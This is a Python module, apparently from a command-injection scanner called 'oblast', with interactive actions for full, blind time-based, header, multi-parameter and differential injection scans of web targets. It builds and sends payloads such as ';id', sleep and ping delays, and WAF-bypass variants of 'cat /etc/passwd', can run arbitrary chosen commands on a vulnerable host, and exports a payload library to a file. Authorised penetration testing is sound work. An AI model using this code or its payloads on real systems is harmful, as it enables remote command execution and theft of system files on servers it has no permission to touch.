"""Interactive scanner modules (menu actions)."""

from __future__ import annotations

import time
import threading
from datetime import datetime
from urllib.parse import urlparse, parse_qs
from concurrent.futures import ThreadPoolExecutor, as_completed
from typing import Optional

from . import DEV, SITE, TOOL
from .collect import _collect_session_opts, _collect_target
from .config import MAX_REQUESTS, MAX_WORKERS, REPORT_DIR
from .deps import HAVE_REQ, requests
from .http import _extract_between, _inject_get_url, _make_echo_payload, _make_markers, _progress, _send, _session
from .identity import _norm_version, _validate_url
from .model import Finding
from .payloads import CMD_LIB, DELIMITERS_ECHO, DELIMITERS_SLEEP, IFS_VARIANTS, _waf_variants
from .report import _ask_save_report
from .ui import C, SEP, _ask, _confirm, _err, _hit, _info, _ok, _pwn, _warn, color, pause, show_banner


def action_scan() -> None:
    show_banner()
    print(color("  ┌─ FULL COMMAND INJECTION SCAN", C.YELLOW + C.BOLD))
    print()

    if not HAVE_REQ:
        _err("pip install requests"); pause(); return

    url, param, method = _collect_target()
    if not url:
        _err("No URL provided."); pause(); return

    print()
    print(color("  ┌─ COMMAND LIBRARY", C.YELLOW + C.BOLD))
    for k, (cmd, desc) in CMD_LIB.items():
        print(f"  {color(k, C.DIM):<8}"
              f"{color(cmd, C.WHITE):<38}"
              f"{color(desc, C.DIM)}")
    print()
    cmd_ch = _ask("Command # or type custom", "1")
    os_cmd = CMD_LIB[cmd_ch][0] if cmd_ch in CMD_LIB else cmd_ch

    print()
    print(color("  ┌─ SCAN SETTINGS", C.YELLOW + C.BOLD))
    waf   = _confirm("WAF bypass variants?", "y")
    conc  = _confirm("Concurrent requests? (faster)", "y")
    delay = float(_ask("Delay between requests (s)", "0"))
    proxy, cookies = _collect_session_opts()

    print()
    session = _session(proxy, cookies)

    _info("Measuring baseline response…")
    base_r, _ = _send(session, url, method, param, "1")
    baseline_size = len(base_r.text) if base_r else 0
    baseline_code = base_r.status_code if base_r else 0
    _info(f"Baseline: {color(str(baseline_size), C.WHITE)} bytes  "
          f"HTTP {color(str(baseline_code), C.WHITE)}")
    print()
    print(color("  ┌─ LIVE RESULTS", C.YELLOW + C.BOLD))
    print()

    mark_s, mark_e = _make_markers()
    findings:  list[Finding]   = []
    tested_cnt = [0]
    stop_evt   = threading.Event()
    cnt_lock   = threading.Lock()

    def _probe(delim: str, cmd_v: str) -> Optional[Finding]:
        if stop_evt.is_set():
            return None
        with cnt_lock:
            if tested_cnt[0] >= MAX_REQUESTS:
                stop_evt.set()
                return None
            tested_cnt[0] += 1
        payload = _make_echo_payload(delim, cmd_v, mark_s, mark_e)
        resp, elapsed = _send(session, url, method, param, payload, quiet=True)

        if resp is None:
            return None

        out = _extract_between(resp.text, mark_s, mark_e)
        if out is not None:
            _progress(delim, elapsed, hit=True)
            stop_evt.set()
            return Finding(
                url, method, param,
                repr(delim), payload, os_cmd, out,
                "echo-marker", elapsed,
                status_code=resp.status_code,
            )
        _progress(delim, elapsed, hit=False)
        if delay > 0:
            time.sleep(delay)
        return None

    pairs: list[tuple[str, str]] = [
        (d, cv)
        for d in DELIMITERS_ECHO
        for cv in (_waf_variants(os_cmd) if waf else [os_cmd])
    ]
    pairs = pairs[:MAX_REQUESTS]

    if conc:
        with ThreadPoolExecutor(max_workers=min(MAX_WORKERS, len(pairs) or 1)) as ex:
            futs = [ex.submit(_probe, d, c) for d, c in pairs]
            for fut in as_completed(futs):
                if stop_evt.is_set() and findings:
                    for f2 in futs:
                        f2.cancel()
                    break
                result = fut.result()
                if result:
                    with cnt_lock:
                        if not findings:
                            findings.append(result)
                    break
    else:
        for delim, cv in pairs:
            result = _probe(delim, cv)
            if result:
                findings.append(result)
                break

    print()
    print(SEP)

    if findings:
        f = findings[0]
        lines = f.output.splitlines()
        print()
        print(color("  ┌─ COMMAND OUTPUT", C.YELLOW + C.BOLD))
        for line in lines[:30]:
            print(f"    {color(line, C.WHITE)}")
        if len(lines) > 30:
            _info(f"…{len(lines) - 30} more lines (see report)")
        print()
        _pwn(f"Injection CONFIRMED via {color(f.delimiter, C.YELLOW)}")
        _hit("Param",        f.param,                C.CYAN)
        _hit("Method",       f.method,               C.YELLOW)
        _hit("Command",      f.cmd,                  C.WHITE)
        _hit("Elapsed",      f"{f.elapsed_ms:.0f}ms", C.GREEN)
        _hit("HTTP status",  f.status_code,          C.DIM)
        _hit("Output lines", len(lines),             C.GREEN)
        print()
        _ask_save_report(url, findings,
                          datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
                          tested_cnt[0])
    else:
        _info("No echo-marker injection confirmed.")
        _info("Recommend: try Blind Injection (option 2).")

    print(SEP)
    pause()


def action_blind() -> None:
    show_banner()
    print(color("  ┌─ BLIND INJECTION  (Time-Based)", C.YELLOW + C.BOLD))
    print()
    _info("Injects sleep commands and measures response latency.")
    _info("A delay ≥ 75% of the sleep value confirms blind injection.")
    print()

    if not HAVE_REQ:
        _err("pip install requests"); pause(); return

    url, param, method = _collect_target()
    if not url:
        _err("No URL provided."); pause(); return

    sleep_sec  = int(_ask("Sleep duration (s)", "5"))
    threshold  = sleep_sec * 0.75            # 75% of sleep = confirmation (seconds)
    proxy, cookies = _collect_session_opts()

    # Payload matrix: all sleep delimiters × IFS variants
    sleep_payloads: list[tuple[str, str]] = []
    for delim in DELIMITERS_SLEEP:
        for ifs in ("${IFS}", " "):
            sleep_cmd = f"sleep{ifs}{sleep_sec}"
            sleep_payloads.append((
                f"1{delim}{sleep_cmd}",
                f"{repr(delim)}  IFS={repr(ifs)}",
            ))
    # Windows alternatives
    sleep_payloads += [
        (f"&ping -n {sleep_sec} 127.0.0.1&", "Windows ping delay"),
        (f"|timeout {sleep_sec}",             "Windows timeout"),
    ]

    session = _session(proxy, cookies)
    _info("Measuring baseline timing (3 samples)…")
    times = []
    for _ in range(3):
        t0 = time.perf_counter()
        _send(session, url, method, param, "1")
        times.append(time.perf_counter() - t0)
    base_s = sum(times) / len(times)
    _info(f"Baseline avg: {color(f'{base_s * 1000:.0f}ms', C.WHITE)}")
    print()
    print(color("  ┌─ TESTING SLEEP PAYLOADS", C.YELLOW + C.BOLD))
    print()

    findings: list[Finding] = []
    for pl, desc in sleep_payloads:
        t0 = time.perf_counter()
        resp, _ = _send(session, url, method, param, pl,
                        timeout=sleep_sec + 12)
        actual_s = time.perf_counter() - t0

        confirmed = actual_s > base_s + threshold

        if confirmed:
            print(f"  {color('[DELAY]', C.RED + C.BOLD)}"
                  f"  {color(desc, C.YELLOW)}")
            print(f"    {color('elapsed', C.DIM)}"
                  f"  {color(f'{actual_s * 1000:.0f}ms', C.RED)}"
                  f"  {color(f'(base≈{base_s * 1000:.0f}ms)', C.DIM)}")
            print(f"    {color('payload', C.DIM)}"
                  f"  {color(pl[:72], C.WHITE)}")
            print()
            findings.append(Finding(
                url, method, param,
                pl, pl, f"sleep {sleep_sec}",
                f"Response delayed {actual_s * 1000:.0f}ms "
                f"(base {base_s * 1000:.0f}ms)",
                "time-based", actual_s * 1000,
                status_code=resp.status_code if resp else 0,
            ))
            break
        else:
            print(f"  {color('[ ]', C.DIM)}"
                  f"  {color(desc[:52], C.DIM)}"
                  f"  {color(f'{actual_s * 1000:.0f}ms', C.DIM)}")

    print()
    print(SEP)
    if findings:
        f = findings[0]
        _pwn("BLIND INJECTION CONFIRMED (time-based delay)")
        _hit("Elapsed",  f"{f.elapsed_ms:.0f}ms",     C.RED)
        _hit("Baseline", f"{base_s * 1000:.0f}ms",    C.DIM)
        _hit("Payload",  f.payload[:62],               C.YELLOW)
        print()
        _ask_save_report(url, findings,
                          datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
                          len(sleep_payloads))
    else:
        _ok("No time-based delay detected.")
        _info("Target may not be injectable, "
              "or sleep is being suppressed.")
    print(SEP)
    pause()


def action_header_inject() -> None:
    show_banner()
    print(color("  ┌─ HEADER INJECTION", C.YELLOW + C.BOLD))
    print()
    _info("Tests OS command injection via HTTP request headers.")
    print()

    if not HAVE_REQ:
        _err("pip install requests"); pause(); return

    url = _ask("Target URL", "http://target.com/page.php")
    if not url:
        _err("No URL provided."); pause(); return

    header_targets = [
        "User-Agent",
        "Referer",
        "X-Forwarded-For",
        "X-Client-IP",
        "X-Real-IP",
        "X-Originating-IP",
        "X-Remote-IP",
        "X-Remote-Addr",
        "Host",
        "Cookie",
    ]

    print(color("  ┌─ HEADERS TO TEST", C.YELLOW + C.BOLD))
    for i, h in enumerate(header_targets, 1):
        print(f"  {color(str(i), C.GREEN)}. {color(h, C.WHITE)}")
    print(f"  {color('0', C.GREEN)}. All")
    print()
    ch = _ask("Select header #", "0")
    if ch == "0":
        headers_to_test = header_targets
    elif ch.isdigit() and 1 <= int(ch) <= len(header_targets):
        headers_to_test = [header_targets[int(ch) - 1]]
    else:
        headers_to_test = header_targets

    print()
    for k, (cmd, desc) in list(CMD_LIB.items())[:10]:
        print(f"  {color(k, C.DIM):<6}{color(cmd, C.WHITE)}")
    print()
    cmd_ch = _ask("Command # or custom", "1")
    os_cmd = CMD_LIB[cmd_ch][0] if cmd_ch in CMD_LIB else cmd_ch
    proxy, cookies = _collect_session_opts()

    session        = _session(proxy, cookies)
    mark_s, mark_e = _make_markers()
    findings: list[Finding] = []

    print()
    print(color("  ┌─ TESTING HEADERS", C.YELLOW + C.BOLD))
    print()

    for header in headers_to_test:
        if findings:
            break
        for delim in (";", "&&", "|", "%0a", "\n"):
            payload = _make_echo_payload(delim, os_cmd, mark_s, mark_e, "test")
            resp, elapsed = _send(
                session, url, "HEADER", header, payload, quiet=True)

            if resp and mark_s in resp.text and mark_e in resp.text:
                out = _extract_between(resp.text, mark_s, mark_e) or ""
                print(f"  {color('[VULN]', C.RED + C.BOLD)}"
                      f"  {color(header, C.YELLOW)}"
                      f"  {color(repr(delim), C.WHITE)}"
                      f"  {color(f'{elapsed:.0f}ms', C.DIM)}")
                for line in out.splitlines()[:10]:
                    print(f"    {color(line, C.WHITE)}")
                findings.append(Finding(
                    url, "HEADER", header,
                    repr(delim), payload, os_cmd, out,
                    "header-echo-marker", elapsed,
                    status_code=resp.status_code,
                ))
                break
            else:
                print(f"  {color('[ ]', C.DIM)}"
                      f"  {color(header[:26], C.DIM)}"
                      f"  {color(repr(delim), C.DIM)}"
                      f"  {color(f'{elapsed:.0f}ms', C.DIM)}")

    print()
    print(SEP)
    if findings:
        _pwn(f"{len(findings)} header injection vector(s) confirmed!")
        _ask_save_report(url, findings,
                          datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
                          len(headers_to_test) * 5)
    else:
        _ok("No header injection confirmed.")
    print(SEP)
    pause()


def action_quick() -> None:
    show_banner()
    print(color("  ┌─ QUICK INJECT", C.YELLOW + C.BOLD))
    print()
    _info("Fast single-command test with echo-marker detection.")
    print()

    if not HAVE_REQ:
        _err("pip install requests"); pause(); return

    url, param, method = _collect_target()
    if not url:
        _err("No URL provided."); pause(); return

    cmd   = _ask("Command", "id")
    delim = _ask("Delimiter", ";")
    proxy, cookies = _collect_session_opts()

    mark_s, mark_e = _make_markers()
    payload        = _make_echo_payload(delim, cmd, mark_s, mark_e)

    _info(f"Payload: {color(payload[:80], C.WHITE)}")
    print()

    session        = _session(proxy, cookies)
    resp, elapsed  = _send(session, url, method, param, payload)

    print(SEP)
    if resp is None:
        _err("No response received."); pause(); return

    out = _extract_between(resp.text, mark_s, mark_e)
    if out is not None:
        _pwn(f"INJECTION CONFIRMED  {color(f'{elapsed:.0f}ms', C.DIM)}")
        print()
        print(color("  ┌─ OUTPUT", C.YELLOW + C.BOLD))
        for line in out.splitlines()[:25]:
            print(f"    {color(line, C.WHITE)}")
    else:
        _info(f"HTTP {resp.status_code}  {elapsed:.0f}ms  "
              f"{len(resp.text)} bytes")
        _warn("Markers not found — command may not have executed,")
        _warn("or output is not reflected in the response body.")
    print(SEP)
    pause()


def action_payloads() -> None:
    show_banner()
    print(color("  ┌─ PAYLOAD BROWSER", C.YELLOW + C.BOLD))
    print()

    print(color("  ┌─ ECHO-MARKER DELIMITERS", C.YELLOW + C.BOLD))
    for d in DELIMITERS_ECHO:
        print(f"  {color(repr(d), C.CYAN)}")

    print()
    print(color("  ┌─ SLEEP DELIMITERS", C.YELLOW + C.BOLD))
    for d in DELIMITERS_SLEEP:
        print(f"  {color(repr(d), C.CYAN)}")

    print()
    print(color("  ┌─ IFS VARIANTS", C.YELLOW + C.BOLD))
    for v in IFS_VARIANTS:
        print(f"  {color(repr(v), C.MAGENTA)}")

    print()
    print(color("  ┌─ COMMAND LIBRARY", C.YELLOW + C.BOLD))
    for k, (cmd, desc) in CMD_LIB.items():
        _hit(f"  [{k}] {cmd}", desc, C.DIM)

    print()
    print(color("  ┌─ WAF BYPASS SAMPLES  (cat /etc/passwd)",
                C.YELLOW + C.BOLD))
    for v in _waf_variants("cat /etc/passwd"):
        print(f"  {color(v, C.MAGENTA)}")

    print()
    if _confirm("Export payload library to file? (y/n)", "n"):
        REPORT_DIR.mkdir(parents=True, exist_ok=True)
        stamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        out   = REPORT_DIR / f"oblast_payloads_{stamp}.txt"
        lines = (
            [f"# {TOOL} v{_norm_version()}  ·  {DEV}  ·  {SITE}",
             f"# Payload library — {stamp}\n",
             "# ── Echo Delimiters ──"]
            + [repr(d) for d in DELIMITERS_ECHO]
            + ["\n# ── Sleep Delimiters ──"]
            + [repr(d) for d in DELIMITERS_SLEEP]
            + ["\n# ── IFS Variants ──"]
            + [repr(v) for v in IFS_VARIANTS]
            + ["\n# ── Commands ──"]
            + [f"{cmd}  # {desc}" for cmd, desc in CMD_LIB.values()]
            + ["\n# ── WAF Bypass (cat /etc/passwd) ──"]
            + _waf_variants("cat /etc/passwd")
        )
        out.write_text("\n".join(lines), encoding="utf-8")
        _ok(f"Exported → {out}")
    pause()


def action_dry_run() -> None:
    show_banner()
    print(color("  ┌─ DRY-RUN / PAYLOAD PREVIEW", C.YELLOW + C.BOLD))
    print()
    _info("Builds the exact payload matrix WITHOUT sending any requests.")
    print()

    url = _ask("Target URL (for display only)", "http://target.example/page.php?id=1")
    param = _ask("Parameter", "id")
    method = _ask("Method [GET/POST/HEADER]", "GET").upper()
    if method not in ("GET", "POST", "HEADER"):
        method = "GET"
    cmd_ch = _ask("Command # or custom", "1")
    os_cmd = CMD_LIB[cmd_ch][0] if cmd_ch in CMD_LIB else cmd_ch
    waf = _confirm("Include WAF bypass variants?", "y")

    mark_s, mark_e = _make_markers()
    variants = _waf_variants(os_cmd) if waf else [os_cmd]
    rows: list[str] = []
    print()
    print(color("  ┌─ ECHO-MARKER PAYLOADS", C.YELLOW + C.BOLD))
    count = 0
    for delim in DELIMITERS_ECHO:
        for cv in variants:
            pl = _make_echo_payload(delim, cv, mark_s, mark_e)
            count += 1
            if count <= 40:
                print(f"  {color(f'{count:03}', C.DIM)}  "
                      f"{color(method, C.YELLOW)} {color(param, C.CYAN)}  "
                      f"{color(repr(delim)[:16], C.MAGENTA)}  "
                      f"{color(pl[:70], C.WHITE)}")
            rows.append(f"{method}\t{param}\t{repr(delim)}\t{pl}")
    print()
    _info(f"Total echo payloads: {count}")
    _info(f"Sleep payloads: {len(DELIMITERS_SLEEP) * 2 + 2}")
    _info(f"Markers: {mark_s} … {mark_e}")
    if url and _validate_url(url) and method == "GET":
        sample = _inject_get_url(url, param,
                                 _make_echo_payload(";", os_cmd, mark_s, mark_e))
        _info(f"Sample GET URL: {color(sample[:100], C.DIM)}")

    if _confirm("Export payload preview to file? (y/n)", "n"):
        REPORT_DIR.mkdir(parents=True, exist_ok=True)
        stamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        out = REPORT_DIR / f"oblast_dryrun_{stamp}.txt"
        out.write_text(
            f"# {TOOL} v{_norm_version()} dry-run — no requests sent\n"
            f"# target={url} param={param} method={method} cmd={os_cmd}\n"
            + "\n".join(rows),
            encoding="utf-8")
        _ok(f"Exported → {out}")
    pause()


def action_multi_param() -> None:
    show_banner()
    print(color("  ┌─ MULTI-PARAMETER SCAN", C.YELLOW + C.BOLD))
    print()
    _info("Tests every query-string parameter with a short echo-marker set.")
    print()

    if not HAVE_REQ:
        _err("pip install requests"); pause(); return

    url = _ask("Target URL with query params",
               "http://target.example/page.php?id=1&q=test")
    if not url or not _validate_url(url):
        _err("Valid http(s) URL required."); pause(); return
    params = list(parse_qs(urlparse(url).query, keep_blank_values=True).keys())
    if not params:
        _err("No query parameters detected in URL."); pause(); return
    _info(f"Parameters: {color(', '.join(params), C.CYAN)}")
    cmd = _ask("Command", "id")
    proxy, cookies = _collect_session_opts()
    session = _session(proxy, cookies)
    mark_s, mark_e = _make_markers()
    findings: list[Finding] = []
    tested = 0
    quick_delims = [";", "&&", "|", "%0a", "&"]

    print()
    print(color("  ┌─ SCANNING PARAMETERS", C.YELLOW + C.BOLD))
    for param in params:
        hit = False
        for delim in quick_delims:
            if tested >= MAX_REQUESTS:
                break
            payload = _make_echo_payload(delim, cmd, mark_s, mark_e)
            resp, elapsed = _send(session, url, "GET", param, payload, quiet=True)
            tested += 1
            if resp:
                out = _extract_between(resp.text, mark_s, mark_e)
                if out is not None:
                    _pwn(f"Param {color(param, C.YELLOW)} via {repr(delim)}")
                    for line in out.splitlines()[:8]:
                        print(f"    {color(line, C.WHITE)}")
                    findings.append(Finding(
                        url, "GET", param, repr(delim), payload, cmd, out,
                        "multi-param-echo", elapsed,
                        status_code=resp.status_code))
                    hit = True
                    break
            print(f"  {color('[ ]', C.DIM)}  {param:<20} {repr(delim):<10} "
                  f"{color(f'{elapsed:.0f}ms', C.DIM)}")
        if not hit:
            _info(f"No echo hit on {param}")

    print(SEP)
    if findings:
        _pwn(f"{len(findings)} vulnerable parameter(s)")
        _ask_save_report(url, findings,
                          datetime.now().strftime("%Y-%m-%d %H:%M:%S"), tested)
    else:
        _ok("No multi-param echo injection confirmed.")
    pause()


def action_differential() -> None:
    show_banner()
    print(color("  ┌─ RESPONSE DIFFERENTIAL PROBE", C.YELLOW + C.BOLD))
    print()
    _info("Compares baseline vs injected responses (size / status / timing).")
    _info("Heuristic only — confirm with Full Scan or Blind Scan.")
    print()

    if not HAVE_REQ:
        _err("pip install requests"); pause(); return

    url, param, method = _collect_target()
    if not url:
        _err("No URL."); pause(); return
    proxy, cookies = _collect_session_opts()
    session = _session(proxy, cookies)

    _info("Collecting baseline…")
    base_r, base_ms = _send(session, url, method, param, "1", quiet=True)
    if base_r is None:
        _err("Baseline request failed."); pause(); return
    base_len = len(base_r.content)
    base_code = base_r.status_code
    _info(f"Baseline HTTP {base_code}  {base_len} bytes  {base_ms:.0f}ms")

    probes = [
        (";id", "unix ;id"),
        ("&&id", "unix &&id"),
        ("|id", "unix |id"),
        ("%0aid", "unix %0aid"),
        ("&whoami", "win &whoami"),
        ("'|id|'", "quote break |id|"),
        ('";id;"', 'double-quote ;id'),
    ]
    print()
    print(color("  ┌─ DIFFERENTIAL RESULTS", C.YELLOW + C.BOLD))
    suspects = []
    for pl, desc in probes:
        resp, ms = _send(session, url, method, param, pl, quiet=True)
        if resp is None:
            print(f"  {color('[!]', C.ORANGE)}  {desc:<22}  no response")
            continue
        d_len = len(resp.content) - base_len
        d_code = resp.status_code != base_code
        d_time = ms > base_ms + 800
        flags = []
        if abs(d_len) >= 32:
            flags.append(f"Δsize={d_len:+d}")
        if d_code:
            flags.append(f"code={resp.status_code}")
        if d_time:
            flags.append(f"slow={ms:.0f}ms")
        if flags:
            print(f"  {color('[?]', C.ORANGE)}  {desc:<22}  "
                  f"{color(' '.join(flags), C.YELLOW)}")
            suspects.append((desc, pl, flags, ms, resp.status_code))
        else:
            print(f"  {color('[ ]', C.DIM)}  {desc:<22}  "
                  f"{color(f'{ms:.0f}ms size={len(resp.content)}', C.DIM)}")

    print()
    if suspects:
        _warn(f"{len(suspects)} anomalous response(s) — verify with Full/Blind scan.")
    else:
        _ok("No significant differentials detected.")
    pause()
